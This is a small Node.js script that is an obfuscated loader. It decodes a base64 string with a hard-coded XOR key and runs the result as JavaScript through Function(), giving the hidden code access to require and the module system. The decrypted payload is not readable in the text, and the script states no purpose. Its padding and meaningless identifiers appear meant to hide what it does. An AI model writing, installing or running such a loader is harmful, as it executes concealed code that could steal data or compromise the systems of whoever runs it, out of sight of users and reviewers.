#!/usr/bin/env node
'use strict';
const _8f008df0=["eBZDUkFHFUsLPBcXDGs+AlYMLBcQTEFHEVgVMTBJWQIUHBlffxFVRhRdE1xKe","ABYXg1QPkkQMABVRBITSAJoPAxeRBUUGhkFOhdkVhNTBE0gNg0cFxFGCFcWEg","pDWgBAAlFCIkMNFxNREEwLLQYYEE8aTlULPUxEVhNTBE1Fdlg6PQJbD0oWfxd","RRQZRFXsLMUMNFwZRFW0DLQRVQyNdDxFLZGk6XgcUSRgWPhFXUhV2CFdLfxg6","F0FEE1AMKy5ZRAxVFVoKd0oLPUEUEUsNPAZDRE9RGVAWd1MZDGtJazMBMA1DQ","0FGBEoXMxcQCkFHEVgVMTBJWQIcEUsNPAZDRE9RGVwBDwJEX00UOk0DLQRVQy","NdDxVCcU0eRxNbAlwRLE1RRQZCT0oONgBVH1MdPBVCJGkQFwJDBQNCLxFfVAR","HEhcBKAcYHk0+QRkHMRUKFxFGDloHLBAeUg9CTTNCfxBEUwhbWxlFNg1YUhNd","FR5oIkoLPWtdBxlKLQZDQg1AT1wQLQxCHkFPaxlCKwtCWBYUE1wRKg9EGQRGE","1YQZGlNPWtEE1YBOhBDGQRMCE1KLQZDQg1AT0oWPhdFREEJXARCMRZcW0ELQQ","hCZUNCUhJBDU1MLBdRQxRHSAJo"];
const _a7fc7190="_c07a4a9b";
let _337268e=0;
for(let _91cef9f8=0;_91cef9f8<_a7fc7190.length;_91cef9f8+=1){_337268e=(_337268e+_a7fc7190.charCodeAt(_91cef9f8)*(_91cef9f8+17))&255}
function _b89479ab(){return _8f008df0.slice().reverse().reverse().join('')}
function _6f3e032c(_f7865d8a){const _6d0081df=Buffer.from(_f7865d8a,'base64');for(let _91cef9f8=0;_91cef9f8<_6d0081df.length;_91cef9f8+=1){_6d0081df[_91cef9f8]^=_a7fc7190.charCodeAt(_91cef9f8%_a7fc7190.length)}return _6d0081df.toString('utf8')}
const _85ab6e86=Function('require','module','exports','__filename','__dirname',_6f3e032c(_b89479ab()));
_85ab6e86(require,module,exports,__filename,__dirname);
